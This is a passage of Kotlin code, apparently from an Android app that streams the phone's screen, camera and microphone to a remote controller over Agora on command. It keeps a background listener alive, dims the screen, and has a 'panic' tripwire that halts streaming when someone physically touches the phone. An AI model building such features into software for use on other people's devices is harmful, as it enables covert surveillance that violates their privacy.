        screenCaptureParameters.videoCaptureParameters.height = encHeight
        screenCaptureParameters.videoCaptureParameters.framerate = 15
        
        rtcEngine?.startScreenCapture(screenCaptureParameters)
        applyAudioEngineState(isAudioStreamEnabled)

        isScreenCaptureActive = true
        isCameraCaptureActive = false
        isWebRTCActive = true
        
        // Reset the Panic Protocol timer here to give the stream a 5-second grace 
        // period to settle without triggering from immediate launcher refresh events
        ControlService.stampDashboardCommand()

        // Enable Dynamic Tripwire to catch physical touches — but DELAY it by 5 seconds
        // so the user's last touch on the MediaProjection dialog doesn't immediately trigger panic
        Handler(Looper.getMainLooper()).postDelayed({
            if (isWebRTCActive) {
                ControlService.getSharedInstance()?.enableDynamicTripwire()
            }
        }, 5000)

        val options = ChannelMediaOptions()
        options.publishScreenCaptureVideo = true
        options.publishScreenCaptureAudio = false
        options.publishCameraTrack = false
        options.publishMicrophoneTrack = isAudioStreamEnabled
        options.autoSubscribeAudio = true
        options.autoSubscribeVideo = true
        options.clientRoleType = Constants.CLIENT_ROLE_BROADCASTER

        val result = if (!isRtcJoined) {
            val joinRes = rtcEngine?.joinChannel(currentRtcToken, channelName, dynamicUid, options)
            if (joinRes == 0) isRtcJoined = true
            joinRes
        } else {
            rtcEngine?.updateChannelMediaOptions(options)
        }
        if (result == 0) {
            Log.d(TAG, "RTC screen capture channel active")
        } else {
            Log.e(TAG, "Failed to join/update RTC channel with error code: $result")
        }
    }

    private fun sendCameraReply(enabled: Boolean, useBackCamera: Boolean, error: String? = null) {
        val reply = JSONObject()
        reply.put("type", "CAMERA_REPLY")
        reply.put("enabled", enabled)
        reply.put("useBackCamera", useBackCamera)
        if (error != null) {
            reply.put("error", error)
        }
        Handler(Looper.getMainLooper()).post {
            rtmChannel?.sendMessage(rtmClient?.createMessage(reply.toString()), null)
        }
    }

    private fun handleCameraSwitch(enableCamera: Boolean, useBackCamera: Boolean) {
        try {
            if (rtcEngine == null) {
                initializeAgoraEngine()
            }
            if (enableCamera) {
                val hasCamPerm = androidx.core.content.ContextCompat.checkSelfPermission(
                    context,
                    android.Manifest.permission.CAMERA
                ) == android.content.pm.PackageManager.PERMISSION_GRANTED
                if (!hasCamPerm) {
                    Log.e(TAG, "CAMERA permission not granted.")
                    sendCameraReply(false, useBackCamera, "CAMERA permission is not granted on the phone.")
                    return
                }

                // Stop any prior camera capture so Front <-> Back switching rebinds cleanly
                if (isCameraCaptureActive) {
                    try {
                        rtcEngine?.stopCameraCapture(Constants.VideoSourceType.VIDEO_SOURCE_CAMERA_PRIMARY)
                    } catch (ignored: Exception) {}
                }

                val cameraConfig = io.agora.rtc2.video.CameraCapturerConfiguration(
                    io.agora.rtc2.video.CameraCapturerConfiguration.CaptureFormat(1280, 720, 15)
                )
                cameraConfig.cameraDirection = if (useBackCamera) {
                    io.agora.rtc2.video.CameraCapturerConfiguration.CAMERA_DIRECTION.CAMERA_REAR
                } else {
                    io.agora.rtc2.video.CameraCapturerConfiguration.CAMERA_DIRECTION.CAMERA_FRONT
                }

                rtcEngine?.enableVideo()
                rtcEngine?.startCameraCapture(Constants.VideoSourceType.VIDEO_SOURCE_CAMERA_PRIMARY, cameraConfig)
                applyAudioEngineState(isAudioStreamEnabled)

                val options = ChannelMediaOptions()
                options.publishCameraTrack = true
                options.publishScreenCaptureVideo = false
                options.publishScreenCaptureAudio = false
                options.publishMicrophoneTrack = isAudioStreamEnabled
                options.autoSubscribeAudio = true
                options.autoSubscribeVideo = true
                options.clientRoleType = Constants.CLIENT_ROLE_BROADCASTER

                if (!isRtcJoined) {
                    isWebRTCActive = true
                    val res = rtcEngine?.joinChannel(currentRtcToken, channelName, dynamicUid, options)
                    if (res == 0) isRtcJoined = true
                    Log.d(TAG, "Joined RTC channel directly for camera stream (back=$useBackCamera), res=$res")
                } else {
                    isWebRTCActive = true
                    val res = rtcEngine?.updateChannelMediaOptions(options)
                    Log.d(TAG, "Updated RTC channel to camera stream (back=$useBackCamera), res=$res")
                }
                isCameraCaptureActive = true
                ControlService.stampDashboardCommand()
                Handler(Looper.getMainLooper()).postDelayed({
                    if (isWebRTCActive && !isExpectingMediaProjection) {
                        ControlService.getSharedInstance()?.enableDynamicTripwire()
                    }
                }, 5000)
                sendCameraReply(true, useBackCamera, null)
            } else {
                // Switch back from camera to phone screen
                try {
                    rtcEngine?.stopCameraCapture(Constants.VideoSourceType.VIDEO_SOURCE_CAMERA_PRIMARY)
                } catch (ignored: Exception) {}
                isCameraCaptureActive = false

                if (!isScreenCaptureActive) {
                    // Started directly in camera-only mode; request screen stream via Trampoline
                    Log.d(TAG, "Screen capture not yet active; launching ProjectionTrampolineActivity to switch to phone screen.")
                    isExpectingMediaProjection = true
                    Handler(Looper.getMainLooper()).postDelayed({ isExpectingMediaProjection = false }, 30000)
                    val intent = Intent(context, com.rcl.androidstreamcontrol.ProjectionTrampolineActivity::class.java)
                    intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP)
                    try {
                        context.startActivity(intent)
                    } catch (e: Exception) {
                        Log.e(TAG, "Failed to start TrampolineActivity for screen switch", e)
                    }
                } else {
                    applyAudioEngineState(isAudioStreamEnabled)
                    val options = ChannelMediaOptions()
                    options.publishCameraTrack = false
                    options.publishScreenCaptureVideo = true
                    options.publishScreenCaptureAudio = false
                    options.publishMicrophoneTrack = isAudioStreamEnabled
                    rtcEngine?.updateChannelMediaOptions(options)
                    Log.d(TAG, "Switched RTC channel back to phone screen stream")
                }
                sendCameraReply(false, useBackCamera, null)
            }
        } catch (e: Exception) {
            Log.e(TAG, "Failed to switch camera", e)
            sendCameraReply(false, useBackCamera, "Camera switch error: ${e.message}")
        }
    }

    fun triggerPanicStop() {
        val reply = JSONObject()
        reply.put("type", "STREAM_STOPPED_PANIC")
        Handler(Looper.getMainLooper()).post {
            try {
                rtmChannel?.sendMessage(rtmClient?.createMessage(reply.toString()), null)
            } catch (_: Exception) {}
        }
        stopScreenCaptureAndLeave()
    }

    fun ensureIdleAfterUnlock() {
        if (!isWebRTCActive) {
            isScreenCaptureActive = false
            isCameraCaptureActive = false
            isAudioStreamEnabled = false
            restoreBrightnessIfDimmed()
        }
    }

    fun stopScreenCaptureAndLeave() {
        Log.d(TAG, "Gracefully stopping capture and leaving RTC channel")
        isWebRTCActive = false
        isExpectingMediaProjection = false
        isRtcJoined = false
        isScreenCaptureActive = false
        isCameraCaptureActive = false
        isAudioStreamEnabled = false
        
        ControlService.getSharedInstance()?.disableDynamicTripwire()
        
        try { rtcEngine?.muteLocalAudioStream(true) } catch (_: Exception) {}
        try { rtcEngine?.enableLocalAudio(false) } catch (_: Exception) {}
        try { rtcEngine?.stopCameraCapture(Constants.VideoSourceType.VIDEO_SOURCE_CAMERA_PRIMARY) } catch (_: Exception) {}
        try { rtcEngine?.stopScreenCapture() } catch (_: Exception) {}
        rtcEngine?.leaveChannel()
        restoreBrightnessIfDimmed()
        // Note: We intentionally do NOT destroy RtcEngine or RTM here! 
        // We want the background service to remain alive to listen for the next START_STREAM command.
    }

    fun disconnect() {
        Log.d(TAG, "Disconnecting from Agora")
        isWebRTCActive = false
        isRtcJoined = false
        isScreenCaptureActive = false
        isCameraCaptureActive = false
        try { rtcEngine?.stopCameraCapture(Constants.VideoSourceType.VIDEO_SOURCE_CAMERA_PRIMARY) } catch (_: Exception) {}
        try { rtcEngine?.stopScreenCapture() } catch (_: Exception) {}
        rtcEngine?.leaveChannel()
        RtcEngine.destroy()
        rtcEngine = null

        rtmChannel?.leave(null)
        rtmClient?.logout(null)
        rtmClient?.release()
        rtmClient = null
    }
}
